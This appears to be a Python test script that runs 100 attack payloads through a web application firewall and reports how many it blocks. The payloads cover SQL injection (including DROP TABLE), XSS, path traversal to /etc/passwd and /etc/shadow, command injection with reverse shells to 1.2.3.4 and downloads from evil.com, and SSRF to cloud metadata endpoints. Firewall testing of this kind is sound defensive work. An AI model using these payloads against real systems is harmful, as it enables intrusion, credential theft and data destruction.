from waf import WAFGuard
w = WAFGuard()

payloads = []
# SQLi - 25
for p in ["' OR 1=1 --", "' OR '1'='1", "1; DROP TABLE users", "UNION SELECT * FROM users", "admin' --", "' UNION SELECT password FROM users --", "1 AND SLEEP(5)", "1' AND BENCHMARK(1000000,MD5(1))", "' OR 1=1#", "1; SELECT * FROM information_schema.tables", "' OR 'x'='x", "1' OR 1=1 --", "') OR ('1'='1", "1 AND 1=1", "1' AND '1'='1", "LOAD_FILE('/etc/passwd')", "1 INTO OUTFILE '/tmp/pwn'", "'; EXEC xp_cmdshell", "1' UNION ALL SELECT NULL--", "' OR SLEEP(5)--", "1; WAITFOR DELAY '0:0:5'", "admin' OR '1'='1' --", "' OR 1=1 LIMIT 1--", "1 AND (SELECT COUNT(*) FROM users)>0", "1' OR 'a'='a"]:
    payloads.append(p)
# XSS - 25
for p in ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>", "javascript:alert(1)", "<iframe src=javascript:alert(1)>", "<body onload=alert(1)>", "<details open ontoggle=alert(1)>", "<select><style><img src=x onerror=alert(1)>", "<script>document.cookie</script>", "<a href=javascript:alert(1)>click</a>", "<img src=x onerror=eval('alert(1)')>", "<svg><script>alert(1)</script></svg>", "<input onfocus=alert(1) autofocus>", "<math><mi//xlink:href='data:x,<script>alert(1)</script>'>", "<form><button formaction=javascript:alert(1)>", "<isindex formaction=javascript:alert(1)>", "<object data=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==>", "<embed src=javascript:alert(1)>", "<video><source onerror=alert(1)>", "<audio src=x onerror=alert(1)>", "<div onmouseover=alert(1)>hover</div>", "<marquee onstart=alert(1)>", "<keygen onfocus=alert(1) autofocus>", "<textarea onfocus=alert(1) autofocus>", "<script>alert(document.cookie)</script>"]:
    payloads.append(p)
# Path Traversal - 15
for p in ["../../etc/passwd", "../../../etc/shadow", "..\\..\\windows\\system32", "%2e%2e%2fetc%2fpasswd", "....//....//etc/passwd", "/etc/passwd", "..%2f..%2f..%2fetc/passwd", "....\\\\....\\\\windows\\system32", "../../config.php", "..;/..;/etc/passwd", "%252e%252e%252fetc%252fpasswd", "..%c0%af..%c0%afetc/passwd", "/var/www/../../etc/passwd", "....//etc/shadow", "..\\..\\..\\windows\\win.ini"]:
    payloads.append(p)
# RCE - 20
for p in ["; cat /etc/passwd", "| cat /etc/passwd", "&& ls -la", "; ls -la", "$(cat /etc/passwd)", "`cat /etc/passwd`", "; system('id')", "exec('id')", "popen('ls')", "wget http://evil.com/shell.sh", "curl http://evil.com/shell.sh", "nc -e /bin/bash 1.2.3.4 4444", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "; ping -c 1 evil.com", "| ping -c 1 evil.com", "&& cat /etc/shadow", "; id", "|| id", "&& whoami", "; whoami"]:
    payloads.append(p)
# SSRF / Other - 15
for p in ["http://169.254.169.254/latest/meta-data/", "http://metadata.google.internal/", "http://localhost/admin", "http://127.0.0.1/admin", "http://0.0.0.0/admin", "file:///etc/passwd", "dict://127.0.0.1:11211/stats", "gopher://127.0.0.1:6379/_INFO", "http://[::1]/admin", "https://169.254.169.254/computeMetadata/v1/", "http://internal-service/admin", "http://10.0.0.1/admin", "http://192.168.1.1/admin", "http://172.17.0.1/admin", "ftp://internal/admin"]:
    payloads.append(p)

print(f"Total payloads: {len(payloads)}")
blocked = 0
missed = []
for p in payloads:
    r = w.check(p)
    if r["blocked"]: blocked += 1
    else: missed.append(p)
print(f"Blocked: {blocked} / {len(payloads)}")
print(f"Success Rate: {blocked/len(payloads)*100:.1f}%")
if missed:
    print("MISSED:")
    for m in missed: print(" -", m)
else:
    print("ALL 100 BLOCKED - PASS ✅")
